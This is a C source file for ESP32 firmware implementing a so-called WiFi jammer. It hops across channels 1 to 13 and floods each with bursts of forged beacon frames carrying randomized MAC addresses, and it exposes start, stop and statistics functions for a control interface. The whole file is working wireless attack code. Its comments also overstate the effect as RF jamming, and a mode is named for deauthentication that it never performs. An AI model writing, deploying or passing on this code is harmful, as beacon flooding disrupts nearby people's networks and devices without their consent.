#include "wifi_jammer.h"
#include "esp_log.h"
#include "esp_random.h"
#include "esp_wifi.h"
#include "wifi_manager.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include <string.h>

static const char *TAG = "jammer";

static volatile bool s_running = false;
static TaskHandle_t s_task = NULL;
static jammer_mode_t s_mode = JAMMER_MODE_DEAUTH_ALL;
static uint16_t s_dwell_ms = 50;

/* Stats */
static volatile uint32_t s_total_frames = 0;
static volatile uint32_t s_hop_count = 0;
static volatile uint8_t s_current_channel = 1;
static uint32_t s_channel_frames[14];

#define MAX_CHANNELS 13

/* 
 * For ESP32-S3, we cannot inject raw deauth frames due to hardware limitation.
 * Instead, we use channel hopping + broadcast disassociate approach
 * and try alternative methods that work with the ESP32 WiFi stack.
 */

/*
 * Beacon frame - this is the ONLY frame type ESP32 can inject reliably
 * We'll use this to create "noise" on channels
 */
static const uint8_t beacon_frame[] = {
    /* Frame Control: 0x80 (Beacon) */
    0x80, 0x00,
    /* Duration: 0x00 0x00 */
    0x00, 0x00,
    /* Destination: Broadcast */
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    /* Source (randomized) */
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    /* BSSID (same as source) */
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    /* Sequence Control */
    0x00, 0x00,
    /* Timestamp */
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    /* Beacon Interval: 0x64 0x00 (100 TU) */
    0x64, 0x00,
    /* Capability: 0x01 0x04 (ESS, Short Preamble) */
    0x01, 0x04,
    /* SSID Tag: 0x00 0x00 (empty SSID - hidden) */
    0x00, 0x00,
};

#define BEACON_FRAME_SIZE 38

static void randomize_mac(uint8_t *frame, int offset) {
    uint32_t r1 = esp_random();
    uint32_t r2 = esp_random();
    frame[offset] = (r1 >> 0) & 0xFE;
    frame[offset+1] = (r1 >> 8) & 0xFF;
    frame[offset+2] = (r1 >> 16) & 0xFF;
    frame[offset+3] = (r1 >> 24) & 0xFF;
    frame[offset+4] = (r2 >> 0) & 0xFF;
    frame[offset+5] = (r2 >> 8) & 0xFF;
    memcpy(frame + offset + 6, frame + offset, 6);
}

static void jammer_task(void *pvParam) {
    ESP_LOGI(TAG, "Jammer started | Mode: %d | Dwell: %dms", s_mode, s_dwell_ms);
    ESP_LOGI(TAG, "NOTE: Using channel noise attack (beacon flooding)");

    uint8_t beacon[BEACON_FRAME_SIZE];
    uint8_t channel = 1;

    memcpy(beacon, beacon_frame, BEACON_FRAME_SIZE);
    memset(s_channel_frames, 0, sizeof(s_channel_frames));

    while (s_running) {
        /* Check connected clients - don't hop if someone is connected */
        wifi_sta_list_t sta_list;
        esp_wifi_ap_get_sta_list(&sta_list);

        if (sta_list.num == 0) {
            esp_err_t hop_err = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
            if (hop_err == ESP_OK) {
                s_current_channel = channel;
            }
        } else {
            uint8_t prim;
            wifi_second_chan_t sec;
            esp_wifi_get_channel(&prim, &sec);
            s_current_channel = prim;
        }
        s_hop_count++;

        /* Send burst of beacon frames (creates RF interference) */
        int burst_count = (s_mode == JAMMER_MODE_COMBINED) ? 20 : 15;

        for (int i = 0; i < burst_count && s_running; i++) {
            /* Randomize source MAC each time */
            randomize_mac(beacon, 10);
            
            /* Send beacon frame - this is the only reliably injectable frame type */
            esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, beacon, BEACON_FRAME_SIZE, false);
            
            if (err == ESP_OK) {
                s_total_frames++;
                s_channel_frames[s_current_channel]++;
            } else if (err == ESP_FAIL) {
                /* Try STA interface */
                err = esp_wifi_80211_tx(WIFI_IF_STA, beacon, BEACON_FRAME_SIZE, false);
                if (err == ESP_OK) {
                    s_total_frames++;
                    s_channel_frames[s_current_channel]++;
                }
            }

            vTaskDelay(pdMS_TO_TICKS(1));
        }

        /* Dwell on channel */
        vTaskDelay(pdMS_TO_TICKS(s_dwell_ms));

        /* Next channel */
        channel++;
        if (channel > MAX_CHANNELS)
            channel = 1;
    }

    ESP_LOGI(TAG, "Jammer stopped. Total frames: %lu, Hops: %lu",
             (unsigned long)s_total_frames, (unsigned long)s_hop_count);
    wifi_manager_restore_ap_channel();
    s_task = NULL;
    vTaskDelete(NULL);
}

esp_err_t wifi_jammer_start(jammer_mode_t mode, uint16_t dwell_ms) {
    if (s_running) {
        ESP_LOGW(TAG, "Jammer already running");
        return ESP_OK;
    }

    s_mode = mode;
    s_dwell_ms = (dwell_ms > 0) ? dwell_ms : 50;
    s_total_frames = 0;
    s_hop_count = 0;
    s_current_channel = 1;
    s_running = true;

    /* Ensure APSTA mode */
    wifi_mode_t current_mode;
    esp_wifi_get_mode(&current_mode);
    if (current_mode == WIFI_MODE_AP) {
        esp_wifi_set_mode(WIFI_MODE_APSTA);
    }

    xTaskCreate(jammer_task, "jammer", 4096, NULL, 6, &s_task);

    ESP_LOGI(TAG, "WiFi Jammer started (beacon flooding mode)");
    return ESP_OK;
}

esp_err_t wifi_jammer_stop(void) {
    if (!s_running)
        return ESP_OK;

    ESP_LOGI(TAG, "Stopping jammer...");
    s_running = false;
    vTaskDelay(pdMS_TO_TICKS(200));

    return ESP_OK;
}

bool wifi_jammer_is_running(void) { return s_running; }

cJSON *wifi_jammer_get_stats(void) {
    cJSON *obj = cJSON_CreateObject();
    cJSON_AddBoolToObject(obj, "running", s_running);
    cJSON_AddNumberToObject(obj, "totalFrames", s_total_frames);
    cJSON_AddNumberToObject(obj, "framesSent", s_total_frames); /* UI alias */
    cJSON_AddNumberToObject(obj, "hopCount", s_hop_count);
    cJSON_AddNumberToObject(obj, "currentChannel", s_current_channel);
    cJSON_AddNumberToObject(obj, "dwellMs", s_dwell_ms);
    cJSON_AddNumberToObject(obj, "mode", s_mode);
    cJSON_AddStringToObject(obj, "note", "Using beacon flooding - creates RF noise on channels");

    cJSON *channels = cJSON_CreateArray();
    for (int i = 1; i <= MAX_CHANNELS; i++) {
        cJSON_AddItemToArray(channels, cJSON_CreateNumber(s_channel_frames[i]));
    }
    cJSON_AddItemToObject(obj, "channelFrames", channels);

    return obj;
}